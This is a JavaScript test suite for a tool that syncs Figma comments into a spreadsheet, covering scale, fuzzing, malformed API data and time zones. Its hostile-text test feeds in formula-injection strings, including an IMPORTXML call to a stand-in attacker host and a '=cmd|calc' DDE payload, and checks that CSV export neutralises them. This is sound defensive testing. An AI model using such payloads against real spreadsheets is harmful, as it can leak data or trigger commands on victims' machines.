/**
 * Stress and abuse tests. They check the promises that matter when a team
 * relies on the sheet:
 *   1. one row per thread, never a duplicate
 *   2. nothing ever seen is lost
 *   3. the bot never changes what a person typed
 *   4. the Log only grows
 *   5. a sync with nothing new writes nothing
 */
const test = require('node:test');
const assert = require('node:assert/strict');
const core = require('../core/core.js');
const { Workbook } = require('../cli/workbook.js');

const S = { fileKey: 'STRESSfileKEY000000000', timeZone: 'UTC', bucket: 'day' };

/* small seeded random generator, so a failure can be replayed */
function rng(seed) {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6D2B79F5) >>> 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}
const iso = (ms) => new Date(ms).toISOString();
const T0 = Date.UTC(2026, 0, 5, 9, 0, 0);

function bigFile(threads, repliesEach) {
  const comments = [];
  let id = 100000;
  for (let t = 0; t < threads; t++) {
    const root = String(id++);
    comments.push({
      id: root, parent_id: '', user: { handle: 'User ' + (t % 23) }, created_at: iso(T0 + t * 60000),
      resolved_at: t % 3 === 0 ? iso(T0 + t * 60000 + 3600000) : null,
      message: 'Thread ' + t + ': please look at the spacing here', client_meta: { node_id: (t % 40) + ':1' },
      order_id: String(t + 1), reactions: t % 5 === 0 ? [{ user: { handle: 'User 1' }, emoji: ':+1:' }] : []
    });
    for (let r = 0; r < repliesEach; r++) {
      comments.push({
        id: String(id++), parent_id: root, user: { handle: 'User ' + ((t + r) % 23) },
        created_at: iso(T0 + t * 60000 + (r + 1) * 1000), resolved_at: null,
        message: 'Reply ' + r + ' on thread ' + t, client_meta: null, order_id: null, reactions: []
      });
    }
  }
  return comments;
}

test('scale: 5,000 threads / 20,000 comments', () => {
  const comments = bigFile(5000, 3);
  const wb = new Workbook();
  const now = iso(T0 + 86400000 * 10);

  let t = Date.now();
  const first = core.fhPlanSync({ tabs: wb.read(), figma: { comments }, settings: S, now });
  const firstMs = Date.now() - t;
  wb.apply(first.ops);
  assert.equal(wb.tabs.Inbox.length, 5000);
  assert.equal(wb.tabs.Raw.length, 20000);

  /* file half of them, so Functions / Versions / Timeline carry real weight */
  wb.tabs.Inbox.forEach((row, i) => {
    if (i % 2) return;
    row[5] = 'Area ' + (i % 8) + ' / Feature ' + (i % 50) + ' / Part ' + (i % 200);
    row[6] = 'v' + (1 + (i % 3));
    if (i % 10 === 0) row[7] = 'v' + (2 + (i % 3));
  });
  wb.apply(core.fhPlanSync({ tabs: wb.read(), figma: { comments }, settings: S, now }).ops);

  t = Date.now();
  const quiet = core.fhPlanSync({ tabs: wb.read(), figma: { comments }, settings: S, now });
  const quietMs = Date.now() - t;
  assert.deepEqual(quiet.ops, [], 'a quiet heartbeat writes nothing at all');

  /* 1% of threads change */
  const changed = comments.map((c, i) => (i % 400 === 0 ? { ...c, message: c.message + ' (edited)' } : c));
  t = Date.now();
  const delta = core.fhPlanSync({ tabs: wb.read(), figma: { comments: changed }, settings: S, now });
  const deltaMs = Date.now() - t;
  wb.apply(delta.ops);
  assert.equal(delta.events.filter((e) => e.type === 'Edited').length, 50);
  assert.equal(wb.tabs.Inbox.length, 5000);

  console.log(`    first import ${firstMs} ms | quiet heartbeat ${quietMs} ms | 1% changed ${deltaMs} ms` +
    ` | timeline rows ${wb.tabs.Timeline.length} | functions ${wb.tabs.Functions.length}`);
  assert.ok(firstMs < 15000 && quietMs < 15000 && deltaMs < 15000, 'stays far inside the 6-minute Apps Script limit');
});

test('fuzz: 300 random rounds of people and Figma changing things at once', () => {
  for (const seed of [1, 2, 3]) {
    const rand = rng(seed);
    const pick = (list) => list[Math.floor(rand() * list.length)];
    const wb = new Workbook();
    let live = [];
    const everSeen = new Set();
    let nextId = 5000, clock = T0, logLen = 0;
    const paths = ['Nav', 'Nav / Search', 'Checkout / Pay', 'Checkout / Pay / Card', 'Profile', 'checkout / pay'];
    const hidden = [];

    for (let round = 0; round < 100; round++) {
      clock += 60000 * (1 + Math.floor(rand() * 600));
      /* --- Figma side --- */
      for (let k = 0; k < 4; k++) {
        const roll = rand();
        const roots = live.filter((c) => !c.parent_id);
        if (roll < 0.30 || !roots.length) {
          live.push({ id: String(nextId++), parent_id: '', user: { handle: pick(['Amy', 'Ben', 'Chloe']) },
            created_at: iso(clock + k), resolved_at: null, message: 'Comment ' + nextId,
            client_meta: rand() < 0.7 ? { node_id: pick(['1:1', '2:2', '3:3']) } : { x: 1, y: 2 }, order_id: '1', reactions: [] });
        } else if (roll < 0.50) {
          live.push({ id: String(nextId++), parent_id: pick(roots).id, user: { handle: pick(['Amy', 'Ben', 'Dee']) },
            created_at: iso(clock + k), resolved_at: null, message: pick(['Agreed', 'Reply ' + nextId, '+1 from me']),
            client_meta: null, order_id: null, reactions: [] });
        } else if (roll < 0.62) {
          const c = pick(live); c.message = c.message + ' ✎';
        } else if (roll < 0.74) {
          const c = pick(roots); c.resolved_at = c.resolved_at ? null : iso(clock + k);
        } else if (roll < 0.84) {
          const c = pick(live);
          c.reactions = c.reactions.length ? [] : [{ user: { handle: pick(['Amy', 'Ben']) }, emoji: pick([':+1:', ':eyes:']) }];
        } else if (roll < 0.93) {
          const c = pick(roots);
          const gone = live.filter((x) => x.id === c.id || x.parent_id === c.id);
          live = live.filter((x) => !gone.includes(x));
          hidden.push(...gone);
        } else if (hidden.length) {
          const back = hidden.splice(0, hidden.length).filter((x) => !x.parent_id || rand() < 2);
          live.push(...back);
        }
      }
      /* --- people side: file, re-file, sort the sheet, add stray rows --- */
      wb.tabs.Inbox.forEach((row) => {
        if (rand() < 0.15) row[5] = pick(paths);
        if (rand() < 0.10) row[6] = pick(['v1', 'v2', 'V2']);
        if (rand() < 0.05) row[7] = pick(['v2', 'v3']);
        if (rand() < 0.05) row[8] = 'note ' + round;
      });
      if (rand() < 0.3) wb.tabs.Inbox.sort(() => rand() - 0.5);
      if (rand() < 0.1) wb.tabs.Inbox.push(['', '', '', '', '', 'stray note someone typed', '', '', '', '', '', '', '', '', '', '', '', '']);
      if (rand() < 0.2 && wb.tabs.Versions.length) pick(wb.tabs.Versions)[3] = 'described in round ' + round;
      if (rand() < 0.2 && wb.tabs.Functions.length) pick(wb.tabs.Functions)[1] = pick(['Focus', 'Side', '']);

      /* --- one sync; sometimes Figma is unreachable --- */
      const offline = rand() < 0.15;
      const figma = offline ? null : { comments: JSON.parse(JSON.stringify(live)) };
      const userBefore = new Map(wb.tabs.Inbox.filter((r) => r[0]).map((r) => [r[0], r.slice(5, 9).join('|')]));
      const now = iso(clock + 1000);
      const plan = core.fhPlanSync({ tabs: wb.read(), figma, settings: S, now });
      wb.apply(plan.ops);
      if (!offline) live.forEach((c) => everSeen.add(c.id));

      const ids = wb.tabs.Inbox.map((r) => r[0]).filter(Boolean);
      assert.equal(new Set(ids).size, ids.length, `seed ${seed} round ${round}: duplicate thread row`);
      const rawIds = new Set(wb.tabs.Raw.map((r) => r[0]));
      everSeen.forEach((id) => assert.ok(rawIds.has(id), `seed ${seed} round ${round}: lost comment ${id}`));
      wb.tabs.Inbox.forEach((r) => {
        if (userBefore.has(r[0])) assert.equal(r.slice(5, 9).join('|'), userBefore.get(r[0]), `seed ${seed}: user cells changed`);
      });
      assert.ok(wb.tabs.Log.length >= logLen, 'log never shrinks');
      logLen = wb.tabs.Log.length;
      const seqs = wb.tabs.Log.map((r) => Number(r[0]));
      assert.ok(seqs.every((n, i) => n === i + 1), `seed ${seed}: log numbering broken`);
      if (offline) assert.equal(plan.events.length, 0, 'offline never invents events');

      const again = core.fhPlanSync({ tabs: wb.read(), figma, settings: S, now });
      assert.deepEqual(again.ops, [], `seed ${seed} round ${round}: second pass still wanted to write`);
    }
    const liveRoots = live.filter((c) => !c.parent_id).length;
    const openOrResolved = wb.tabs.Inbox.filter((r) => r[0] && r[9] !== 'No longer in Figma').length;
    assert.equal(openOrResolved, liveRoots, `seed ${seed}: live threads and sheet disagree`);
  }
});

test('hostile text: formulas, huge comments, emoji, right-to-left, CSV', () => {
  const nasty = ['=IMPORTXML("http://evil.example","//a")', '+1 from me', "'Save' is unclear", '@amy please check',
    '-- minus start', 'line one\nline two\r\nline three', '"quoted", with, commas', 'שלום עולם مرحبا', '🔥'.repeat(500),
    'x'.repeat(120000), '   padded   ', '1.0', 'TRUE', '2026-01-01', ''];
  const comments = nasty.map((message, i) => ({ id: String(900 + i), parent_id: '', user: { handle: '=cmd|calc' },
    created_at: iso(T0 + i * 1000), resolved_at: null, message, client_meta: null, order_id: '1', reactions: [] }));
  const wb = new Workbook();
  const now = iso(T0 + 100000);
  wb.apply(core.fhPlanSync({ tabs: wb.read(), figma: { comments }, settings: S, now }).ops);
  assert.equal(wb.tabs.Inbox.length, nasty.length);
  wb.tabs.Raw.forEach((r) => assert.ok(r[3].length <= 40010, 'cells stay under the 50,000 character limit'));
  assert.deepEqual(core.fhPlanSync({ tabs: wb.read(), figma: { comments }, settings: S, now }).ops, [],
    'odd text never looks "edited" on the next sync');

  /* a sheet that prefixes guarded text with the invisible marker must read back the same */
  const prefixed = wb.read();
  prefixed.Raw.forEach((r) => { if (/^[=+']/.test(r[3])) r[3] = core.FH_ZWSP + r[3]; });
  prefixed.Inbox.forEach((r) => { if (/^[=+']/.test(r[4])) r[4] = core.FH_ZWSP + r[4]; });
  const plan = core.fhPlanSync({ tabs: prefixed, figma: { comments }, settings: S, now });
  assert.equal(plan.events.length, 0);

  const csv = wb.csv('Inbox');
  assert.ok(!/(^|,)=IMPORTXML/m.test(csv), 'CSV export cannot run a formula');
  assert.ok(csv.includes("'=IMPORTXML"));
});

test('odd API answers: empty file, duplicates, orphan replies, bad dates', () => {
  const wb = new Workbook();
  const now = iso(T0);
  const empty = core.fhPlanSync({ tabs: wb.read(), figma: { comments: [] }, settings: S, now });
  assert.deepEqual(empty.ops, []);
  const c = { id: '1', parent_id: '', user: null, created_at: 'not a date', resolved_at: undefined, message: null,
    client_meta: null, reactions: null };
  const orphan = { id: '2', parent_id: '777', user: { handle: 'Ben' }, created_at: iso(T0), message: 'reply to a deleted root' };
  wb.apply(core.fhPlanSync({ tabs: wb.read(), figma: { comments: [c, c, orphan] }, settings: S, now }).ops);
  assert.equal(wb.tabs.Raw.length, 2, 'the duplicate is dropped');
  assert.equal(wb.tabs.Inbox.length, 2, 'the orphan reply still gets a row');
  assert.equal(wb.tabs.Inbox.find((r) => r[0] === '1')[3], 'Unknown');
  assert.deepEqual(core.fhPlanSync({ tabs: wb.read(), figma: { comments: [c, c, orphan] }, settings: S, now }).ops, []);
});

test('time zones: a daylight-saving night does not move comments between days', () => {
  const NY = core.fhSettings({ bucket: 'day', timeZone: 'America/New_York' });
  assert.equal(core.fhBucket('2026-03-08T06:59:00Z', NY), '2026-03-08 Sun');
  assert.equal(core.fhBucket('2026-03-08T07:01:00Z', NY), '2026-03-08 Sun');
  assert.equal(core.fhLocal('2026-03-08T06:59:00Z', NY), '2026-03-08 01:59');
  assert.equal(core.fhLocal('2026-03-08T07:01:00Z', NY), '2026-03-08 03:01');
  assert.equal(core.fhBucket('2026-11-01T05:30:00Z', core.fhSettings({ bucket: 'hour', timeZone: 'America/New_York' })),
    '2026-11-01 01:00');
  assert.equal(core.fhUserWhen('2026-3-9', NY), '2026-03-09 00:00');
  assert.equal(core.fhUserWhen(new Date('2026-03-09T04:00:00Z'), NY), '2026-03-09 00:00');
  assert.equal(core.fhUserWhen('someday', NY), '');
});
